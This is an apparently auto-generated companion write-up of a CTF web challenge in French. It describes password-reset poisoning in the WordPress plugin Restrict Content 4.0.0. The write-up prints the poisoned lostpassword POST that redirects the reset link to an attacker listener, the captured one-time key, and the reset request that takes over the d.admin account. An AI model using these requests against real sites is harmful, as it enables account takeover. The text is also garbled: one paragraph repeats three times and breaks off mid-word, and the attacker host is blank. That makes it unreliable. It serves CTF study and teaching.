# Inside Job : Q1 · CVE-2026-9273 Reset Password Poisoning

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8DB88D1F7D1EA492`
> Repository: DazBot13-boopt/hackerlab-benin-2026-wu
> Original path: web/inside-job1.md
> Source: https://github.com/DazBot13-boopt/hackerlab-benin-2026-wu/blob/facce28709e521f4750037cadaaef9d6356eb723/web/inside-job1.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Hackerlab Benin 2026 Wu
**Difficulty:** 

## Description

Le plugin WordPress Restrict Content 4.0.0 accepte un paramètre rc_redirect dans le flow de mot de passe oublié. Un bot interne clique les liens de reset : on empoisonne l'URL pour récupérer le token one-time de d.admin et prendre son compte.

## Concept

Le plugin WordPress Restrict Content 4.0.0 accepte un paramètre rc_redirect dans le flow de mot de passe oublié. Un bot interne clique les liens de reset : on empoisonne l'URL pour récupérer le token one-time de d.admin et prendre son compte.

## Objective

Reproduce the documented solution for Inside Job : Q1 · CVE-2026-9273 Reset Password Poisoning and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Phases

### exploitation: Exploitation

Le flow lostpassword construit un lien de reset contenant key=...&login=d.admin et l'envoie par mail. Si un paramètre rc_redirect est fourni dans la requête POST, ce paramètre remplace la base de l'URL dans le mail envoyé. On ouvre un listener HTTP et on déclenche le reset : Un bot interne ({target_ip}) suit automatiquement les liens de reset. Il clique l'URL empoisonnée et notre listener reçoit : On utilise cette clé pour finaliser le reset et se connecter en tant que d.admin : Le cookie wordpr

```bash
POST /espace-client/?rc_action=lostpassword
rc_user_login=d.admin&rc_redirect=http://:8081/
```

### exploitation: Exploitation (command 2)

Le flow lostpassword construit un lien de reset contenant key=...&login=d.admin et l'envoie par mail. Si un paramètre rc_redirect est fourni dans la requête POST, ce paramètre remplace la base de l'URL dans le mail envoyé. On ouvre un listener HTTP et on déclenche le reset : Un bot interne ({target_ip}) suit automatiquement les liens de reset. Il clique l'URL empoisonnée et notre listener reçoit : On utilise cette clé pour finaliser le reset et se connecter en tant que d.admin : Le cookie wordpr

Documented artifact:
GET /?action=rp&key=XXXXXXXXXXXXXXXXXXXX&login=d.admin

### exploitation: Exploitation (command 3)

Le flow lostpassword construit un lien de reset contenant key=...&login=d.admin et l'envoie par mail. Si un paramètre rc_redirect est fourni dans la requête POST, ce paramètre remplace la base de l'URL dans le mail envoyé. On ouvre un listener HTTP et on déclenche le reset : Un bot interne ({target_ip}) suit automatiquement les liens de reset. Il clique l'URL empoisonnée et notre listener reçoit : On utilise cette clé pour finaliser le reset et se connecter en tant que d.admin : Le cookie wordpr

```bash
POST /espace-client/?rc_action=reset-password
rc_user_login=d.admin&key=XXXXXXXXXXXXXXXXXXXX&rc_new_password=NewPass1!
```

## Source

- Repository: `DazBot13-boopt/hackerlab-benin-2026-wu`
- Path: `web/inside-job1.md`
- Commit: `facce28709e521f4750037cadaaef9d6356eb723`
- URL: https://github.com/DazBot13-boopt/hackerlab-benin-2026-wu/blob/facce28709e521f4750037cadaaef9d6356eb723/web/inside-job1.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
